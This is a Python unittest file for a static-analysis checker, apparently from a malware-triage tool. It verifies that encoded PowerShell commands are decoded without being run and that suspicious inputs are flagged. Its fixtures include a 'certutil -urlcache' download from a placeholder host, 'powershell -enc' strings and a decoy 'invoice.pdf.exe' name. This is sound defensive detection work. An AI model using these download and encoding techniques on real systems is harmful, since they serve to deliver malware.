import base64
import unittest
from decompai.static_analysis.context_checks import inspect

class ContextTests(unittest.TestCase):
    def report(self, text='', name='file.exe'):
        return dict(filename=name, stages={}, findings=[], evidence=[], properties={'strings':[
            dict(text=text, offset=32, encoding='ASCII')]})

    def test_encoded_command_is_decoded_without_execution(self):
        command='Write-Output "hello"'
        encoded=base64.b64encode(command.encode('utf-16le')).decode()
        report=self.report('powershell -enc '+encoded)
        inspect(report)
        self.assertEqual(report['decoded_commands'][0]['text'],command)
        self.assertFalse(report['decoded_commands'][0]['executed'])
        self.assertEqual(len(report['findings']),1)

    def test_utf16_evidence_coordinates_and_jsonb_safe_decoded_text(self):
        payload = base64.b64encode(('Write-Output "ok"' + chr(0)).encode('utf-16le')).decode()
        report = self.report('prefix powershell -enc ' + payload)
        report['properties']['strings'][0]['encoding'] = 'UTF-16LE'
        inspect(report)
        decoded, = report['decoded_commands']
        self.assertEqual(decoded['source_offset'], 32 + 2 * len('prefix '))
        self.assertNotIn(chr(0), decoded['text'])
        self.assertEqual(report['evidence'][0]['offset'], decoded['source_offset'])

    def test_unread_file_has_no_filename_findings(self):
        report = self.report(name='file.pdf.exe')
        report['input_status'] = 'unread'
        inspect(report)
        self.assertEqual(report['stages']['context'], 'skipped')
        self.assertFalse(report['findings'])

    def test_truncated_base64_prefix_is_not_exported_as_complete_command(self):
        payload = base64.b64encode('Write-Output "ok!"'.encode('utf-16le')).decode()
        report = self.report('powershell -enc ' + payload)
        row = report['properties']['strings'][0]
        row['length'] = len(row['text']) + 4
        inspect(report)
        self.assertEqual(len(report['findings']), 1)
        self.assertNotIn('decoded_commands', report)

    def test_names_and_command_context(self):
        report=self.report(name='invoice.pdf.exe'); inspect(report)
        self.assertEqual(len(report['findings']),1)
        report=self.report('someprogram -enc AAAAAAAAAAAAAAAAAAAA'); inspect(report)
        self.assertFalse(report['findings'])
        report=self.report('certutil -urlcache -f https://example.invalid/a'); inspect(report)
        self.assertEqual(len(report['findings']),1)
